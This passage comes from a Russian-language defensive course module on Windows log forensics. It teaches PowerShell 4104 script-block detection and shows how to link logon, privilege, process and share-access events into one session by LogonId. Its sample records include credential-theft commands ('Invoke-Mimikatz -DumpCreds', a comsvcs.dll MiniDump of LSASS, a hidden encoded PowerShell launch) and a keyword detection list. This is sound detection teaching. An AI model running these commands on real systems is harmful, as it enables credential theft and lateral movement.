    <Provider Name="Microsoft-Windows-PowerShell" Guid="{a0c1853b-5c40-4b15-8b6f-4b6c0b2e1a9f}"/>
    <EventID>4104</EventID>
    <TimeCreated SystemTime="2024-06-07T08:42:41.903Z"/>
  </System>
  <EventData>
    <Data Name="MessageNumber">1</Data>
    <Data Name="MessageTotal">1</Data>
    <Data Name="ScriptBlockText">Invoke-Mimikatz -DumpCreds</Data>
    <Data Name="Path" />
    <Data Name="RunspaceId">f3c0a9e2-11ab-4a6d-9c31-88e2f04b7d10</Data>
  </EventData>
</Event>""",
"""<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
  <System>
    <Provider Name="Microsoft-Windows-PowerShell" Guid="{a0c1853b-5c40-4b15-8b6f-4b6c0b2e1a9f}"/>
    <EventID>4104</EventID>
    <TimeCreated SystemTime="2024-06-07T09:15:02.771Z"/>
  </System>
  <EventData>
    <Data Name="MessageNumber">1</Data>
    <Data Name="MessageTotal">1</Data>
    <Data Name="ScriptBlockText">Get-ChildItem C:\\\\Reports -Filter *.xlsx</Data>
    <Data Name="Path" />
    <Data Name="RunspaceId">8b71c5d0-45fa-4e02-b8aa-33c0d9e61244</Data>
  </EventData>
</Event>""",
]

def fields(rec_xml):
    root = ET.fromstring(rec_xml)
    d = {}
    for el in root.iter():
        tag = el.tag.split("}")[-1]
        if tag == "Data" and el.get("Name"):
            d[el.get("Name")] = (el.text or "").strip()
        if tag == "EventID":
            d["EventID"] = el.text.strip()
        if tag == "TimeCreated":
            d["Time"] = el.get("SystemTime")
    return d

SUSPECT = ["iex", "invoke-expression", "downloadstring", "frombase64string",
           "-enc", "hidden", "mimikatz", "new-object net.webclient"]

hits = 0
for r in RECORDS:
    f = fields(r)
    text = f.get("ScriptBlockText", "").lower()
    tokens = [t for t in SUSPECT if t in text]
    if tokens:
        hits += 1
        print("=== подозрительный скрипт-блок ===")
        print("время :", f.get("Time"))
        print("Path  :", f.get("Path") or "(пусто = интерактивный запуск без файла)")
        print("токены:", ", ".join(tokens))
        print("текст :", f.get("ScriptBlockText", "")[:110])
print("итого: подозрительных блоков", hits, "из", len(RECORDS))` },
        { type: 'callout', variant: 'warn', title: '4104 — индикатор запуска, а не детект', text: 'Легитимных скрипт-блоков на хосте — тысячи в день. Правила пишите по СОДЕРЖИМОМУ ScriptBlockText:комбинации токенов, IOCs,конструкции обхода AMSI— а не по самому факту 4104.И держите парадокс в голове: чем больше обфусцирует атакующий, тем заметнее он в 4104— обфусцированный блок в чистом окружении сам по себе сигнал.' },
      ],
    },
    {
      id: 'm05-ch8',
      title: 'Корреляция: от Security 4624 до атаки',
      summary: 'LogonId как ключ сшивки: 4624 -> 4672 -> 4688 -> 5140 на реальных фрагментах XML; разбор каждого поля; коррелятор одной сессии; цепочки и техники ATT&CK.',
      blocks: [
        { type: 'p', text: 'Одиночный EventIDотвечает на вопрос «что произошло»; цепочка — на «что это значит». Разберём рабочую связку Security-канала: сетевой вход (4624),выдача привилегий (4672),создание процессов (4688),доступ к административной шаре (5140)— и ключ, который сшивает их в одну историю без эвристик.' },
        { type: 'sub', text: 'Ключ корреляции: LogonId' },
        { type: 'p', text: 'При каждом успешном входе Windowsсоздаёт сессию входа и выдаёт ей идентификатор — поле TargetLogonIdв 4624.Всё, что дальше происходит в этой сессии, несёт тот же идентификатор в SubjectLogonId: 4672, 4688, 5140, 5145, 4663, 4657.Вытащив TargetLogonIdиз одного 4624,вы вытащите из миллионов записей всё, что сделал этот вход. Два ограничения: LogonIdуникален только в пределах машины, и живёт он до завершения сессии (4634/4647).' },
        { type: 'code', title: '4624: сетевой вход — разбор по полям', lang: 'xml', code: `<EventData>
  <Data Name="SubjectUserSid">S-1-0-0</Data>            <- кто инициировал (для сети - аноним)
  <Data Name="TargetUserName">svc_backup</Data>         <- кто вошёл
  <Data Name="TargetLogonId">0x8A7B2F1</Data>           <- КЛЮЧ всей дальнейшей корреляции
  <Data Name="LogonType">3</Data>                       <- сеть: SMB/WMI/WinRM (не консоль, не RDP)
  <Data Name="AuthenticationPackageName">NTLM</Data>    <- NTLM там, где ждёшь Kerberos - красный флаг
  <Data Name="WorkstationName">WS-FIN-04</Data>         <- имя станции-источника
  <Data Name="IpAddress">10.10.14.23</Data>             <- IP-источник
  <Data Name="IpPort">49661</Data>                      <- порт источника
  <Data Name="ElevatedToken">%%1842</Data>              <- токен повышен (ELEVATED)
</EventData>` },
        { type: 'table', head: ['Поле 4624', 'Что проверять'], rows: [
          ['LogonType', '3 — сеть (SMB, WMI, WinRM); 10 — RDP; 2 — консоль; svc-аккаунт с type 2/10 — аномалия'],
          ['AuthenticationPackageName', 'NTLM на доменной машине, где ожидается Kerberos, — признак Pass-the-Hash (T1550.002)'],
          ['IpAddress + IpPort', 'источник вне списка легитимных станций = латеральное перемещение'],
          ['ElevatedToken', 'повышенный токен: сессия может дотягиваться до критичных объектов'],
          ['TargetLogonId', 'ключ JOIN: все SubjectLogonId этого значения — поведение сессии'],
        ] },
        { type: 'code', title: '4672: какие привилегии получила сессия', lang: 'xml', code: `<EventData>
  <Data Name="SubjectUserName">svc_backup</Data>
  <Data Name="SubjectLogonId">0x8A7B2F1</Data>          <- тот же ключ, что TargetLogonId в 4624
  <Data Name="PrivilegeList">SeSecurityPrivilege SeBackupPrivilege
    SeRestorePrivilege SeDebugPrivilege SeLoadDriverPrivilege</Data>
</EventData>` },
        { type: 'p', text: '4672пишется автоматически для каждого входа с привилегиями — настраивать его не нужно. Анализ: PrivilegeListсравнивается с профилем учётки. SeDebugPrivilegeу сервисной учётки резервного копирования — повод спросить, зачем (этой привилегией открывают LSASS); SeLoadDriverPrivilege— путь к загрузке своего драйвера.' },
        { type: 'code', title: '4688: процессы сессии с деревом и командами', lang: 'xml', code: `<EventData>
  <Data Name="SubjectLogonId">0x8A7B2F1</Data>          <- чья сессия породила процесс
  <Data Name="NewProcessId">0x13a4</Data>               <- PID нового процесса
  <Data Name="ProcessId">0x9d0</Data>                   <- PID родителя
  <Data Name="NewProcessName">C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe</Data>
  <Data Name="ParentProcessName">C:\\\\Windows\\\\System32\\\\cmd.exe</Data>
  <Data Name="CommandLine">powershell -nop -w hidden -enc SQBFAFgA...</Data>
  <Data Name="TokenElevationType">%%1937</Data>          <- высокий токен
</EventData>` },
        { type: 'code', title: '5140: доступ к административной шаре', lang: 'xml', code: `<EventData>
  <Data Name="SubjectLogonId">0x8A7B2F1</Data>          <- снова ключ сессии
  <Data Name="ShareName">\\\\*\\\\ADMIN$</Data>              <- административный доступ к C:\\\\Windows
  <Data Name="SharePath">\\\\??\\\\C:\\\\Windows</Data>
  <Data Name="IpAddress">10.10.14.23</Data>             <- источник совпадает с 4624
</EventData>` },
        { type: 'p', text: '5140фиксирует само подключение к шаре. ShareName\\\\*\\ADMIN$ означает: с удалённой машины обратились к административному каталогу Windows— типично для копирования инструмента или подготовки удалённого исполнения (PsExec, WMI-remote).Требует включённого аудита File Share (m05-ch2);для имён конкретных файлов нужен 5145 (Detailed File Share).' },
        { type: 'table', head: ['EventID', 'Смысл', 'Что проверять'], rows: [
          ['4624', 'успешный вход', 'LogonType, пакет аутентификации, источник, TargetLogonId'],
          ['4672', 'привилегии входа', 'привилегии, не свойственные учётке (SeDebug у сервиса)'],
          ['4688', 'создание процесса', 'дерево (parent-child), CommandLine, элевация'],
          ['5140', 'подключение к шаре', 'ADMIN$/C$, источник, частота'],
          ['5145', 'операции на шаре детально', 'имена файлов, доступ WriteData - копирование инструментов'],
          ['4634/4647', 'завершение сессии', 'границы жизни LogonId для окна корреляции'],
        ] },
        { type: 'code', title: 'Коррелятор: пять записей -> связанный timeline одной сессии', lang: 'python', runnable: true, code: `import xml.etree.ElementTree as ET

# Пять записей из Security.evtx одного окна: сетевой вход NTLM, выдача
# привилегий, два процесса и доступ к административной шаре.
# Связка между записями — LogonId (TargetLogonId у 4624 == SubjectLogonId у остальных).
RECORDS = [
"""<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
  <System>
    <Provider Name="Microsoft-Windows-Security-Auditing" Guid="{54849625-5478-4994-a5ba-3e3b0328c30d}"/>
    <EventID>4624</EventID>
    <TimeCreated SystemTime="2024-06-07T08:41:12.348721Z"/>
  </System>
  <EventData>
    <Data Name="SubjectUserSid">S-1-0-0</Data>
    <Data Name="TargetUserName">svc_backup</Data>
    <Data Name="TargetDomainName">CORP</Data>
    <Data Name="TargetLogonId">0x8A7B2F1</Data>
    <Data Name="LogonType">3</Data>
    <Data Name="AuthenticationPackageName">NTLM</Data>
    <Data Name="WorkstationName">WS-FIN-04</Data>
    <Data Name="IpAddress">10.10.14.23</Data>
    <Data Name="IpPort">49661</Data>
    <Data Name="ElevatedToken">%%1842</Data>
  </EventData>
</Event>""",
"""<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
  <System>
    <Provider Name="Microsoft-Windows-Security-Auditing" Guid="{54849625-5478-4994-a5ba-3e3b0328c30d}"/>
    <EventID>4672</EventID>
    <TimeCreated SystemTime="2024-06-07T08:41:12.351014Z"/>
  </System>
  <EventData>
    <Data Name="SubjectUserSid">S-1-5-21-1004336348-1177238915-682003330-1107</Data>
    <Data Name="SubjectUserName">svc_backup</Data>
    <Data Name="SubjectDomainName">CORP</Data>
    <Data Name="SubjectLogonId">0x8A7B2F1</Data>
    <Data Name="PrivilegeList">SeSecurityPrivilege SeBackupPrivilege SeRestorePrivilege SeDebugPrivilege SeLoadDriverPrivilege</Data>
  </EventData>
</Event>""",
"""<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
  <System>
    <Provider Name="Microsoft-Windows-Security-Auditing" Guid="{54849625-5478-4994-a5ba-3e3b0328c30d}"/>
    <EventID>5140</EventID>
    <TimeCreated SystemTime="2024-06-07T08:41:58.120450Z"/>
  </System>
  <EventData>
    <Data Name="SubjectUserSid">S-1-5-21-1004336348-1177238915-682003330-1107</Data>
    <Data Name="SubjectUserName">svc_backup</Data>
    <Data Name="SubjectDomainName">CORP</Data>
    <Data Name="SubjectLogonId">0x8A7B2F1</Data>
    <Data Name="ShareName">\\\\\\\\*\\\\ADMIN$</Data>
    <Data Name="SharePath">\\\\\\\\??\\\\C:\\\\Windows</Data>
    <Data Name="IpAddress">10.10.14.23</Data>
  </EventData>
</Event>""",
"""<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
  <System>
    <Provider Name="Microsoft-Windows-Security-Auditing" Guid="{54849625-5478-4994-a5ba-3e3b0328c30d}"/>
    <EventID>4688</EventID>
    <TimeCreated SystemTime="2024-06-07T08:42:04.871002Z"/>
  </System>
  <EventData>
    <Data Name="SubjectUserSid">S-1-5-21-1004336348-1177238915-682003330-1107</Data>
    <Data Name="SubjectUserName">svc_backup</Data>
    <Data Name="SubjectDomainName">CORP</Data>
    <Data Name="SubjectLogonId">0x8A7B2F1</Data>
    <Data Name="NewProcessId">0x13a4</Data>
    <Data Name="ProcessId">0x9d0</Data>
    <Data Name="NewProcessName">C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe</Data>
    <Data Name="ParentProcessName">C:\\\\Windows\\\\System32\\\\cmd.exe</Data>
    <Data Name="CommandLine">powershell -nop -w hidden -enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0AA...</Data>
    <Data Name="TokenElevationType">%%1937</Data>
  </EventData>
</Event>""",
"""<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
  <System>
    <Provider Name="Microsoft-Windows-Security-Auditing" Guid="{54849625-5478-4994-a5ba-3e3b0328c30d}"/>
    <EventID>4688</EventID>
    <TimeCreated SystemTime="2024-06-07T08:42:39.402881Z"/>
  </System>
  <EventData>
    <Data Name="SubjectUserSid">S-1-5-21-1004336348-1177238915-682003330-1107</Data>
    <Data Name="SubjectUserName">svc_backup</Data>
    <Data Name="SubjectDomainName">CORP</Data>
    <Data Name="SubjectLogonId">0x8A7B2F1</Data>
    <Data Name="NewProcessId">0x15f0</Data>
    <Data Name="ProcessId">0x13a4</Data>
    <Data Name="NewProcessName">C:\\\\Windows\\\\System32\\\\rundll32.exe</Data>
    <Data Name="ParentProcessName">C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe</Data>
    <Data Name="CommandLine">rundll32.exe comsvcs.dll MiniDump 724 0x8A7B2F1:dump.bin full</Data>
    <Data Name="TokenElevationType">%%1937</Data>
  </EventData>
</Event>""",
]

def parse(rec):
    root = ET.fromstring(rec)
    ev = {"Data": {}}
    for el in root.iter():
        tag = el.tag.split("}")[-1]
        if tag == "EventID":
            ev["EventID"] = int(el.text)
        if tag == "TimeCreated":
            ev["Time"] = el.get("SystemTime")[:19]
        if tag == "Data" and el.get("Name"):
            ev["Data"][el.get("Name")] = (el.text or "").strip()
    return ev

events = sorted((parse(r) for r in RECORDS), key=lambda e: e["Time"])

# Реестр сессий входа: TargetLogonId из 4624 -> (пользователь, источник)
sessions = {}
for e in events:
    if e["EventID"] == 4624:
        d = e["Data"]
        sessions[d["TargetLogonId"]] = (d["TargetUserName"], d.get("IpAddress", "-"))

BAD = {"4688": lambda d: "-enc" in d.get("CommandLine", "") or "MiniDump" in d.get("CommandLine", ""),
       "5140": lambda d: "ADMIN$" in d.get("ShareName", "") or "C$" in d.get("ShareName", "")}

print("=== связанный timeline одной сессии входа ===")
for e in events:
    d = e["Data"]
    lid = d.get("SubjectLogonId") or d.get("TargetLogonId") or "-"
    user = sessions.get(lid, ("(вне отслеживаемой сессии)",))[0]
    flag = ""
    for eid, check in BAD.items():
        if str(e["EventID"]) == eid and check(d):
            flag = "  <-- ПОДОЗРИТЕЛЬНО"
    print(e["Time"], "id=%-5s" % e["EventID"], "user=%-12s" % user, "logonId=%s" % lid, flag)
    if e["EventID"] == 4688:
        print("      proc: %s | parent: %s" % (d.get("NewProcessName"), d.get("ParentProcessName")))
        print("      cmd : %s" % d.get("CommandLine", "")[:100])
    if e["EventID"] == 5140:
        print("      share: %s (%s) from %s" % (d.get("ShareName"), d.get("SharePath"), d.get("IpAddress")))

print()
print("сессии входа в окне:", {k: "%s from %s" % v for k, v in sessions.items()})` },
        { type: 'p', text: 'Чтение вывода коррелятора. Одна сессия 0x8A7B2F1учётки svc_backupс станции WS-FIN-04 (10.10.14.23):NTLM-вход по сети -> выдача пяти привилегий -> доступ к ADMIN$ -> powershell -nop -w hidden -enc(родитель cmd.exe)-> rundll32 comsvcs.dll MiniDump.Это классическая пара «латеральное перемещение +дамп кредов», собранная из четырёх записей по одному ключу — ни одной эвристики, ни одного ложного срабатывания.' },
        { type: 'table', head: ['Цепочка', 'Стадия', 'Техника ATT&CK'], rows: [
          ['4624 LogonType 3 + NTLM', 'латеральное перемещение', 'T1550.002 Pass-the-Hash'],
          ['5140 на ADMIN$', 'доставка инструментов', 'T1021.002 SMB/Windows Admin Shares'],
          ['4688 powershell -enc', 'исполнение', 'T1059.001 PowerShell'],
          ['4688 rundll32 comsvcs.dll MiniDump', 'доступ к данным учёток', 'T1003.001 LSASS Memory'],
        ] },
        { type: 'p', text: 'Порядок практики: сначала все 4624окна интереса, сгруппировать по TargetLogonId;затем JOINпо SubjectLogonIdдля каждого подозрительного входа. Пивоты второго порядка: один IpAddressна многих хостах — вероятный foothold;одна учётка, входящая на многие станции, — инструмент движения (m11-ch4).На контроллере домена добавляйте 4768/4769— выдачу билетов Kerberos.' },
        { type: 'callout', variant: 'tip', title: 'Правило одной сессии', text: 'Любая аномалия, которую вы видите (шумный 4688,странный 5140),проверяется одним запросом: какие ещё события носят этот LogonId.Атака почти никогда не ограничивается событием, на котором сработал алерт, — восстановите сессию целиком, прежде чем писать вывод.' },
      ],
    },
  ],
};